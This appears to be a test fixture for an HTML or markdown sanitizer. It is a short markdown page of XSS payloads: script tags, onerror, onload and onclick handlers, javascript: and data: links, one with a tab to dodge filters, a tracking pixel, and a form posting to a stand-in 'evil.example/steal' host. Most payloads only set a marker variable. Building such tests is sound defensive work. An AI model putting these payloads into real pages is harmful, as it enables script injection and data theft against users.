# Untrusted Input Test

Safe paragraph before payload.

<script>window.__xss = 'script-tag';</script>

<img src="x" onerror="window.__xss = 'img-onerror'" alt="broken">

<img src="https://tracking.example.com/pixel.png" alt="Remote chart">

<svg onload="window.__xss = 'svg-onload'"><circle r="10"/></svg>

<iframe src="javascript:window.__xss='iframe'"></iframe>

[Click trap](javascript:window.__xss='js-link')

[Control char trap](java	script:window.__xss='tab-js-link')

[Data HTML trap](data:text/html,<script>window.__xss='data-link'</script>)

<form action="https://evil.example/steal"><button>Steal</button><input type="text" value="trap"></form>

<p onclick="window.__xss='onclick'" style="color:red">Cleaned inline text.</p>
